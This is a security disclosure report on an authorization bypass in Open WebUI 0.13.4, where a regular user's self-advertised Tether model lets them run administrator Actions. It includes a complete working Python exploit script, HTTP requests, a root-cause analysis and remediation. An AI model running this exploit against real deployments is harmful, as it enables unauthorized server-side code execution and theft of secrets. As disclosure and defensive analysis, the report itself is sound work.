# Open WebUI — Regular User Can Execute Administrator Actions (Authorization Bypass)

Vulnerability type: Broken access control / missing authorization (CWE-862 Missing Authorization / CWE-863 Incorrect Authorization / CWE-284)

Product: Open WebUI (open-webui/open-webui, open-source self-hosted AI chat platform)

Affected version: Open WebUI 0.13.4 (local source `package.json` version 0.13.4); re-checked 2026-12-23 — on upstream main, `backend/open_webui/utils/actions.py:52` is still `if model.get('owner_id') != user.id and user.role != 'admin':` and `backend/open_webui/routers/openai.py:281` still writes `'owner_id': user.id` — not fixed (latest release v0.14.3, 2026-12-18).

(SHA-256 of the audited source files (LF-normalized, 0.13.4): `backend/open_webui/utils/actions.py` `af960e5526e2a29c513f85e4a8f4e9506aa599c4564ec3438bbe4b2319158658`; `backend/open_webui/routers/openai.py` `87ab9b61a2dc471b853ddfaaca14e7544d3ababd16e91034d01b0d867d5f20f4`; `backend/open_webui/main.py` `0897d5752afd2c1490eb197440ebd8916bd6cbd76f412bb1a77368c319710b67`; `backend/open_webui/routers/functions.py` `c192f8cd8773f1cc1cba56b83ae4852451b316a98a4e8f052100c2f5720024d7`; `backend/open_webui/routers/tether.py` `9898d1cf1e5e9078bf5b1821e82dad14c53c93867cc82ef71287ef2fc8d0d0cd`)

Prerequisites: the attacker holds an authenticated regular user account (`role=user`, default permissions are sufficient — no workspace/model permissions needed); the administrator has created and enabled at least one `type=action` Function (Action). The Action does not have to be assigned to the attacker's model, nor be global.

Proof-of-concept video: [open-webui-action-authz.mp4](./open-webui-action-authz.mp4) (original submission attachment `演示视频\1-普通用户越权执行管理员Action.mp4`)

# Vendor proof:

Open WebUI official repository: https://github.com/open-webui/open-webui (158,998 stars / 23,105 forks, queried 2026-11-18)

Official Docker image: ghcr.io/open-webui/open-webui ; public FOFA survey (2026-08-30) shows a six-figure number of internet-facing deployments

> [Figure: Open WebUI GitHub repository page]
>
> ![image-20261223234726417](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223234726417.png)

## 1. Vulnerability Description

Open WebUI is a widely used open-source self-hosted AI platform. In its Function system, a `type=action` Action is **server-side Python code written by the administrator** that is invoked on the server during chat. `POST /api/chat/actions/{action_id}` (`main.py:2167-2172`) only requires `get_verified_user`, so any logged-in regular user can call it.

`chat_action()` in `utils/actions.py` contains an "availability gate": for **shared models** (`model.get('owner_id') != user.id`) it runs `check_model_access` and verifies `surfaced_action_ids` — i.e. the Action must be exposed (assigned/authorised) by the model's `actions` list. However, this condition treats any model whose `owner_id` equals the caller as "the caller's own model" and skips all of these checks.

And a **Tether model** (produced by `get_tether_models()` in `routers/openai.py`) is exactly a model reported by the user's own Tether connection — its dict sets `'owner_id'` to `user.id` (line 278). A regular user only needs to connect `/api/v1/tether/connect` with their own renewable session token and advertise a model (e.g. `poc-model`) to make `owner_id != user.id` false → **the whole `surfaced_action_ids` check is skipped**, and the administrator's active Action is executed directly.

In addition, `GET /api/v1/functions/` (`routers/functions.py:48-54`) also only requires `get_verified_user` and returns all Functions (including Action `id` / `type` / `is_active`) to regular users, so the attacker does not need to guess Action IDs.

### 1.1 Entry point: `POST /api/chat/actions/{action_id}` only requires `get_verified_user`

```python
# backend/open_webui/main.py:2167-2172
@app.post('/api/chat/actions/{action_id}')
async def chat_action(request: Request, action_id: str, form_data: dict, user=Depends(get_verified_user)):
    await verify_chat_ownership(form_data.get('chat_id'), user)

    try:
        return await chat_action_handler(request, action_id, form_data, user)
```

> [Code screenshot C1] `backend/open_webui/main.py:2167-2172` — `POST /api/chat/actions/{action_id}` only `Depends(get_verified_user)`
>
> ![image-20261223234830892](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223234830892.png)

### 1.2 Authorization logic: the `owner_id` check skips the entire surfaced check

```python
# backend/open_webui/utils/actions.py:19-58
async def chat_action(request: Request, action_id: str, form_data: dict, user: Any):
    ...
    action = await Functions.get_function_by_id(action_id)
    ...
    models = await add_tether_model(request, user, form_data.get('model'))
    data = form_data
    model_id = data['model']
    if model_id not in models:
        raise Exception('Model not found')
    model = models[model_id]

    # Availability gate — keep this route consistent with the actions a model
    # actually surfaces to the client. ...
    if action.type != 'action' or not action.is_active:
        raise Exception(f'Action not available: {action_id}')

    # The checks apply to shared models; the caller's own models are theirs.
    if model.get('owner_id') != user.id and user.role != 'admin':
        await check_model_access(user, model)
        # model['actions'] entries are '<function_id>' or '<function_id>.<sub_id>';
        # the function id is always the prefix.
        surfaced_action_ids = {item.get('id', '').split('.', 1)[0] for item in model.get('actions', [])}
        if action_id not in surfaced_action_ids:
            raise Exception(f'Action not available: {action_id}')
```

Lines 48-49 only check `action.type == 'action'` and `is_active`; once the condition on line 52 (`if model.get('owner_id') != user.id and user.role != 'admin':`) is false, both `check_model_access` and the `surfaced_action_ids` check are skipped together.

> [Code screenshot C2] `backend/open_webui/utils/actions.py:44-58` — availability gate and `if model.get('owner_id') != user.id and user.role != 'admin':`
>
> ![image-20261223235000744](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223235000744.png)

> [Code screenshot C3] `backend/open_webui/utils/actions.py:32-43` — `add_tether_model(request, user, form_data.get('model'))` adds the attacker-controlled `model` to the model table
>
> ![image-20261223235020377](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223235020377.png)

### 1.3 Tether model: `owner_id = user.id`

```python
# backend/open_webui/routers/openai.py:258-283
@cached(ttl=MODELS_CACHE_TTL, key_builder=lambda _func, user: f'openai_tether_models_{user.id}')
async def get_tether_models(user) -> dict[str, dict]:
    """Models of the OpenAI-compatible connections the user added in Tether, listed through it."""
    ...
    return [
        {
            'id': model_id,
            'name': model_id,
            ...
            'owner_id': user.id,        # line 278
            'base_url': base_url,
            'service': item['service'],
        }
        for model_id in ids
    ]
```

The `/api/v1/tether/connect` WebSocket in `routers/tether.py:35-100` accepts a presence established by any verified user with a renewable session token (`user = await get_verified_user_by_token(token, ...)`, `claims.get('typ') != 'session'` check); `get_tether_models()` then writes the user-reported model with `owner_id: user.id`.

> [Code screenshot C4] `backend/open_webui/routers/openai.py:258-283` — `'owner_id': user.id` in `get_tether_models()` (line 278)
>
> ![image-20261223235118240](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223235118240.png)

> [Code screenshot C5] `backend/open_webui/routers/tether.py:34-57` — `/api/v1/tether/connect` only requires a verified renewable session token
>
> ![image-20261223235147498](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223235147498.png)

### 1.4 Action enumeration: `GET /api/v1/functions/` only requires `get_verified_user`

```python
# backend/open_webui/routers/functions.py:48-54
@router.get('/', response_model=list[FunctionResponse])
async def get_functions(user=Depends(get_verified_user), db: AsyncSession = Depends(get_async_session)):
    if not ENABLE_FUNCTIONS:
        return []

    return await Functions.get_functions(db=db)
```

A regular user can obtain every Function (including the id and `is_active` of `type=action`) — no need to guess the Action ID.

> [Code screenshot C6] `backend/open_webui/routers/functions.py:48-54` — `get_functions()` only requires `get_verified_user` and returns all Functions
>
> ![image-20261223235215200](./Open-WebUI_Action_Authz_Bypass_EN.assets/image-20261223235215200.png)

### 1.5 Full trigger chain

```
Logged-in regular user carol@test.local (role=user, workspace.models=false)
  │  1. POST /api/v1/auths/sessions  obtain a renewable session token
  │  2. GET /api/v1/functions/  enumerate all Functions (get the authz_probe / cmd_probe ids)
  │  3. stdlib WebSocket to /api/v1/tether/connect (with the renewable session token), advertise model "poc-model"
  ▼
routers/openai.py:278  get_tether_models() produces {'id':'poc-model', 'owner_id': carol.id, ...}
  ▼
POST /api/chat/actions/authz_probe
  │  body: {"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
  ▼
main.py:2167  chat_action (get_verified_user passes)
  ▼
utils/actions.py:35  add_tether_model(...) adds poc-model to the model table
utils/actions.py:48  action.type == 'action' && action.is_active  → pass
utils/actions.py:52  model.get('owner_id') != user.id  →  carol.id != carol.id  →  False
                     the whole check_model_access / surfaced_action_ids check is skipped
  ▼
utils/actions.py:77-121  get_function_module_from_cache(action_id) → action(**params)
  ▼
Administrator Action executed by a regular user → returns {"executed":true,"as_user":"carol@test.local","scope":"admin-only-action"}
```

## Exploit Script

`PoC\exp.py` (original script, Python 3.8+, standard library only; the `MODE='authz'` variant, default `ACTION_ID=authz_probe`; environment variables `OWUI_EMAIL` / `OWUI_PASSWORD` / `OWUI_MODEL` select the regular user account and the advertised model):

```python
#!/usr/bin/env python3
"""Open WebUI 0.13.4 - Tether model owner_id bypasses Action authorization.
Stdlib-only PoC. Usage: python exp.py http://TARGET [ACTION_ID]
Optional env: OWUI_EMAIL, OWUI_PASSWORD, OWUI_MODEL.
"""
import base64
import hashlib
import json
import os
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from urllib.parse import urlparse

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://TARGET'
ACTION_ID = sys.argv[2] if len(sys.argv) > 2 else 'authz_probe'
EMAIL = os.environ.get('OWUI_EMAIL', 'carol@test.local')
PASSWORD = os.environ.get('OWUI_PASSWORD', 'Password123!')
MODEL_ID = os.environ.get('OWUI_MODEL', 'poc-model')
MODE = 'authz'

if TARGET == 'http://TARGET':
    print('[!] replace TARGET with the authorised Open WebUI base URL')
    sys.exit(2)


def http_json(method, path, body=None, token=None):
    url = TARGET.rstrip('/') + path
    data = None
    headers = {'Accept': 'application/json'}
    if body is not None:
        data = json.dumps(body).encode()
        headers['Content-Type'] = 'application/json'
    if token:
        headers['Authorization'] = 'Bearer ' + token
    proxy = os.environ.get('HTTP_PROXY') or os.environ.get('http_proxy')
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({'http': proxy, 'https': proxy}))
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with opener.open(req, timeout=25) as r:
            raw = r.read().decode('utf-8', 'replace')
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', 'replace')
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw


def ws_frame(opcode, payload):
    if isinstance(payload, str):
        payload = payload.encode()
    header = bytearray([0x80 | opcode])
    n = len(payload)
    if n < 126:
        header.append(0x80 | n)
    elif n < 65536:
        header.append(0x80 | 126)
        header += struct.pack('!H', n)
    else:
        header.append(0x80 | 127)
        header += struct.pack('!Q', n)
    key = os.urandom(4)
    header += key
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(payload))
    return bytes(header) + masked


def read_exact(sock, n):
    data = b''
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError('websocket closed')
        data += chunk
    return data


def ws_recv(sock):
    b1, b2 = read_exact(sock, 2)
    opcode = b1 & 0x0F
    masked = bool(b2 & 0x80)
    length = b2 & 0x7F
    if length == 126:
        length = struct.unpack('!H', read_exact(sock, 2))[0]
    elif length == 127:
        length = struct.unpack('!Q', read_exact(sock, 8))[0]
    mask = read_exact(sock, 4) if masked else b''
    payload = read_exact(sock, length) if length else b''
    if masked:
        payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    return opcode, payload


def ws_send(sock, opcode, payload):
    sock.sendall(ws_frame(opcode, payload))


def tether_encode(header, data=b''):
    raw = json.dumps(header, separators=(',', ':')).encode()
    return struct.pack('!I', len(raw)) + raw + data


def tether_decode(raw):
    n = struct.unpack('!I', raw[:4])[0]
    return json.loads(raw[4:4 + n]), raw[4 + n:]


class Tether:
    def __init__(self, target, token):
        u = urlparse(target)
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == 'https' else 80)
        self.tls = u.scheme == 'https'
        self.token = token
        self.sock = None
        self.ready = threading.Event()
        self.stop = False
        self.thread = None

    def connect(self):
        raw = socket.create_connection((self.host, self.port), timeout=15)
        if self.tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            raw = ctx.wrap_socket(raw, server_hostname=self.host)
        self.sock = raw
        key = base64.b64encode(os.urandom(16)).decode()
        path = '/api/v1/tether/connect'
        req = (
            f'GET {path} HTTP/1.1\r\nHost: {self.host}:{self.port}\r\n'
            'Upgrade: websocket\r\nConnection: Upgrade\r\n'
            f'Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n'
        )
        self.sock.sendall(req.encode())
        resp = b''
        while b'\r\n\r\n' not in resp:
            resp += self.sock.recv(4096)
        if b' 101 ' not in resp.split(b'\r\n', 1)[0]:
            raise RuntimeError('websocket upgrade failed: ' + resp.split(b'\r\n', 1)[0].decode('latin1'))
        hello = {
            'type': 'hello', 'version': 2, 'connection_id': str(__import__('uuid').uuid4()),
            'name': 'poc-device', 'services': ['openai'],
            'connections': [{'type': 'openai', 'name': 'poc', 'service': 'openai'}],
            'window': 262144, 'max_concurrent_streams': 4, 'token': self.token,
        }
        ws_send(self.sock, 1, json.dumps(hello))
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        try:
            while not self.stop:
                opcode, payload = ws_recv(self.sock)
                if opcode == 8:
                    break
                if opcode == 9:
                    ws_send(self.sock, 10, payload)
                    continue
                if opcode != 2:
                    continue
                header, _ = tether_decode(payload)
                if header.get('type') == 'http-open':
                    sid = header['stream']
                    body = json.dumps({'object': 'list', 'data': [
                        {'id': MODEL_ID, 'object': 'model', 'created': int(time.time()), 'owned_by': 'poc'}
                    ]}).encode()
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'http-response', 'stream': sid, 'sequence': 0, 'status': 200,
                         'headers': {'Content-Type': 'application/json'}}, b''))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'data', 'stream': sid, 'sequence': 1}, body))
                    ws_send(self.sock, 2, tether_encode(
                        {'type': 'end', 'stream': sid, 'sequence': 2}, b''))
                    self.ready.set()
        except Exception:
            pass

    def close(self):
        self.stop = True
        try:
            ws_send(self.sock, 8, b'')
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


def main():
    print(f'[*] target={TARGET} action={ACTION_ID} model={MODEL_ID} mode={MODE}')
    status, data = http_json('POST', '/api/v1/auths/signin', {'email': EMAIL, 'password': PASSWORD})
    if status != 200 or not isinstance(data, dict) or not data.get('token'):
        print(f'[-] signin failed status={status} body={data}')
        return 2
    token = data['token']
    print(f'[+] signin ok user={data.get("email")} role={data.get("role")}')

    status, sess = http_json('POST', '/api/v1/auths/sessions', {'name': 'poc'}, token=token)
    if status != 200 or not isinstance(sess, dict) or not sess.get('token'):
        print(f'[-] session failed status={status} body={sess}')
        return 3
    session_token = sess['token']
    print(f'[+] renewable session ok sid={sess.get("session_id")}')

    status, funcs = http_json('GET', '/api/v1/functions/', token=token)
    if status == 200 and isinstance(funcs, list):
        print('[+] visible actions:', ', '.join(f.get('id', '') for f in funcs if f.get('type') == 'action'))
    else:
        print(f'[-] functions list status={status} body={funcs}')

    tether = Tether(TARGET, session_token)
    tether.connect()
    if not tether.ready.wait(10):
        print('[!] no new /models relay request (cached Tether model); continuing')
    else:
        print('[+] tether presence online; model advertised:', MODEL_ID)

    payload = {'chat_id': 'local:poc:1', 'id': 'msg_poc', 'model': MODEL_ID, 'session_id': 'poc'}
    status, result = http_json('POST', f'/api/chat/actions/{ACTION_ID}', payload, token=token)
    time.sleep(0.5)
    tether.close()
    print(f'[+] action HTTP status={status} response={json.dumps(result, ensure_ascii=False)}')
    if status != 200:
        return 5
    if MODE == 'authz':
        ok = isinstance(result, dict) and result.get('executed') is True
        print(f'AUTHZ_BYPASS={ok} action={ACTION_ID} as_user={result.get("as_user") if isinstance(result, dict) else None}')
        return 0 if ok else 6
    else:
        uid = result.get('uid') if isinstance(result, dict) else None
        ok = bool(uid) and ('uid=' in uid)
        print(f'RCE_CONFIRMED={ok} uid={uid} host={result.get("host") if isinstance(result, dict) else None}')
        return 0 if ok else 6


if __name__ == '__main__':
    sys.exit(main())
```

Minimal HTTP request (the script performs signin → renewable session → functions → Tether WebSocket → actions automatically):

```
POST /api/chat/actions/authz_probe HTTP/1.1
Host: TARGET
Authorization: Bearer <carol-JWT>
Content-Type: application/json
Content-Length: 86

{"chat_id": "local:poc:1", "id": "msg_poc", "model": "poc-model", "session_id": "poc"}
```

Expected response:

```
HTTP/1.1 200 OK
{"executed":true,"as_user":"carol@test.local","scope":"admin-only-action"}
```

Usage:

```
python3 exp.py http://TARGET authz_probe
```

# Code Analysis

## 1. Data flow

```
Regular user (logged in, role=user)
  │  POST /api/v1/auths/sessions           → renewable session token
  │  GET  /api/v1/functions/               → obtains the administrator Action id (type=action)
  │  WS   /api/v1/tether/connect           → advertise model "poc-model"
  │  POST /api/chat/actions/<admin_action_id>
  │       {"chat_id":"local:poc:1","id":"msg_poc","model":"poc-model","session_id":"poc"}
  ▼
main.py:2167-2172  chat_action()  Depends(get_verified_user) → pass
  ▼
utils/actions.py:19 chat_action(request, action_id, form_data, user)
  │  :28  Functions.get_function_by_id(action_id) → the administrator's active Action
  │  :35  models = await add_tether_model(request, user, form_data.get('model'))
  │        └ utils/models.py:527 add_tether_model → openai.get_tether_model(user, 'poc-model')
  │           └ routers/openai.py:258-292 get_tether_models() → 'owner_id': user.id (carol)
  │  :48  action.type == 'action' && action.is_active → pass
  │  :52  model.get('owner_id') != user.id and user.role != 'admin'
  │        → (carol.id != carol.id) == False  →  the whole if block is skipped
  │        (check_model_access and surfaced_action_ids checks are bypassed)
  │  :77  function_module, _, _ = await get_function_module_from_cache(request, action_id)
  │  :121 action(**params) or await action(**params)
  ▼
Administrator Action code executed on the server (with uvicorn process privileges)
```

## 2. Why a regular user can bypass the check

1. `POST /api/chat/actions/{action_id}` only requires `get_verified_user` and has no role/model-authorisation precheck (`main.py:2167-2172`);
2. `chat_action()` only runs `check_model_access` and the `surfaced_action_ids` check when `model.get('owner_id') != user.id and user.role != 'admin'` is true; the design assumes "a model whose owner_id is myself is my own model, so its Actions may be called";
3. But `model` comes from the request body (`form_data['model']`), and `add_tether_model()` lets any logged-in user add a model reported by their own Tether connection; `get_tether_models()` writes `'owner_id': user.id` for these models (`routers/openai.py:278`) — **the owner_id is chosen by the caller**;
4. `/api/v1/tether/connect` only requires the user to present a renewable session token (`routers/tether.py:35-57`), which every regular user has;
5. Result: the line-52 condition is always false → the `surfaced_action_ids` check is skipped → an administrator-created, active Action that is not assigned to any model gets executed.

## 3. Amplification

- `GET /api/v1/functions/` (`routers/functions.py:48-54`) only requires `get_verified_user` and returns all Functions (`id`, `type`, `is_active`, etc.), so a regular user can enumerate the administrator's Action IDs without guessing;
- Whether an Action can be called is tied only to `action.is_active`; once the administrator enables an Action (e.g. a community-installed one), every regular user can call it out of bounds.

## 4. Impact

- An administrator-written Action (server-side Python code) is executed by any regular user with server process privileges;
- Combined with the nature of Actions as server-side code (see the companion report "Open WebUI Action Authorization Bypass Leads to Server-Side Command Execution"), this can further lead to server-side command execution, reading plaintext API keys from the configuration database, `webui.db`, `.webui_secret_key`, and internal-network resources.

## 5. Root cause

1. `chat_action` uses a client-controlled `model` (from the request body) and an `owner_id` produced by the user's own Tether report to decide "is this my model", equating "a model I reported" with "a model I am authorised for";
2. The permission check is coupled with the `owner_id` test in the same `if`; when the condition is false, the `check_model_access` and `surfaced_action_ids` checks are skipped together;
3. `POST /api/chat/actions/{action_id}` only requires `get_verified_user` and performs no independent check of whether the Action is assigned to that model for non-admin users;
4. `GET /api/v1/functions/` exposes all Function metadata to regular users.

## 6. Remediation

1. In `utils/actions.py`, do not use `model.get('owner_id')` to decide "my own model". For non-admin users always verify surfaced:
   ```python
   surfaced = {i.get('id', '').split('.', 1)[0] for i in model.get('actions', [])}
   if user.role != 'admin' and action_id not in surfaced:
       raise HTTPException(403)
   ```
   Or only skip the surfaced check when the DB model record has `model_info.user_id == user.id`; the `owner_id` of temporary Tether models must be treated as an external model;
2. Before invoking an Action, verify against the database that the Action is assigned to that model (e.g. query the `model.actions` relation / `Functions.get_action_models(action_id)`);
3. Make the `routers/functions.py:48` list endpoint admin-only, or only return Actions actually surfaced by the current model;
4. Log an audit event when a non-admin user executes an administrator Action.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | Open WebUI (open-webui/open-webui, self-hosted AI platform) |
| Repository | https://github.com/open-webui/open-webui (158,998 stars / 23,105 forks, queried 2026-11-18); public FOFA survey (2026-08-30) shows a six-figure number of internet-facing deployments |
| Affected version | Open WebUI 0.13.4 (`package.json` version 0.13.4) |
| Re-check status (2026-12-23) | Upstream main's `utils/actions.py:52` is still `if model.get('owner_id') != user.id and user.role != 'admin':`, `routers/openai.py:281` still writes `'owner_id': user.id` — not fixed; no public CVE/issue (existing NVD CVEs for `open-webui` are not this chain) |
| Reproduction environment | Ubuntu 24.10; Open WebUI 0.13.4; Python 3.12; SQLite; Tether enabled by default (`ENABLE_TOOL_SERVERS=True`); target is a local test instance http://TARGET |
| Account and setup | Regular user `carol@test.local` (role=user, `workspace.models=false`, default permissions); administrator created and enabled active Actions: `authz_probe` (returns the executor identity) and `cmd_probe` (subprocess runs id), neither assigned to any model nor global |
| Measured result | Logged in as carol → enumerated functions → Tether advertised `poc-model` → `POST /api/chat/actions/authz_probe` → returns `{"executed":true,"as_user":"carol@test.local","scope":"admin-only-action"}`; `AUTHZ_BYPASS=True`, exp.py exit code 0 |

> [Figure: python3 exp.py executed by carol (role=user) out of bounds against authz_probe, returning executed=true (real terminal, AUTHZ_BYPASS=True / exit=0)]
>
> ![evidence-01-terminal-authz](./Open-WebUI_Action_Authz_Bypass_EN.assets/evidence-01-terminal-authz.png)

> [Figure: Yakit History — signin / sessions / functions / actions chain all HTTP 200, including the POST /api/chat/actions/authz_probe and cmd_probe requests]
>
> ![evidence-02-yakit-authz](./Open-WebUI_Action_Authz_Bypass_EN.assets/evidence-02-yakit-authz.png)

Conclusion: in Open WebUI 0.13.4, any logged-in regular user can bypass the Action surfaced authorization check via a self-created Tether model and execute any Action created and enabled by the administrator. Upstream main still keeps this logic — not fixed.

# Reproduction Steps and Evidence

Environment and prerequisites: Ubuntu 24.10; Open WebUI 0.13.4; Python 3.12; SQLite; Tether enabled by default (`ENABLE_TOOL_SERVERS=True`); target is a local test instance `http://TARGET`. Test account `carol@test.local` (role=user, `workspace.models=false`, default permissions); administrator created and enabled active Actions `authz_probe` / `cmd_probe`, neither assigned to any model and not global.

1. Sign in as carol (`POST /api/v1/auths/signin`) — `workspace.models=false`, default permissions.

2. `GET /api/v1/functions/` enumerates the id and active state of `authz_probe` and `cmd_probe`.

3. Connect `/api/v1/tether/connect` with a standard-library WebSocket (carrying the renewable session token from `POST /api/v1/auths/sessions`) and advertise `poc-model`; the Tether model carries `owner_id=user.id`.

4. Call `POST /api/chat/actions/authz_probe` with a temporary `chat_id=local:poc:1` in the body:

```
POST /api/chat/actions/authz_probe HTTP/1.1
Host: TARGET
Authorization: Bearer <carol-JWT>
Content-Type: application/json
Content-Length: 86

{"chat_id": "local:poc:1", "id": "msg_poc", "model": "poc-model", "session_id": "poc"}
```

5. Returns `{"executed":true,"as_user":"carol@test.local","scope":"admin-only-action"}`, showing the administrator Action is executed by a regular user; the script prints `AUTHZ_BYPASS=True action=authz_probe as_user=carol@test.local`, exit code 0.

Scripted reproduction:

```
python3 exp.py http://TARGET authz_probe
```

> [Figure: full terminal output (step 5) — actual execution screenshot]
>
> ![evidence-01-terminal-authz](./Open-WebUI_Action_Authz_Bypass_EN.assets/evidence-01-terminal-authz.png)

> [Figure: Yakit capture — /api/v1/auths/signin → /api/v1/auths/sessions → /api/v1/functions/ → /api/chat/actions/authz_probe all 200]
>
> ![evidence-02-yakit-authz](./Open-WebUI_Action_Authz_Bypass_EN.assets/evidence-02-yakit-authz.png)

**Evidence files**:

```
PoC\exp.py                                   reproduction script (original submission 漏洞exp\exp.py, MODE='authz')
PoC\README.txt                               script notes
open-webui-action-authz.mp4                  reproduction recording (original submission)
Open-WebUI_Action_Authz_Bypass_EN.md         this report
Open-WebUI_Action_Authz_Bypass_EN.assets\    screenshots
```

# References

1. Open WebUI official repository: https://github.com/open-webui/open-webui

2. `utils/actions.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/utils/actions.py

3. `routers/openai.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/routers/openai.py

4. `routers/tether.py` (0.13.4): https://github.com/open-webui/open-webui/blob/v0.13.4/backend/open_webui/routers/tether.py

5. CWE-862: Missing Authorization: https://cwe.mitre.org/data/definitions/862.html

6. CWE-863: Incorrect Authorization: https://cwe.mitre.org/data/definitions/863.html

7. CWE-284: Improper Access Control: https://cwe.mitre.org/data/definitions/284.html
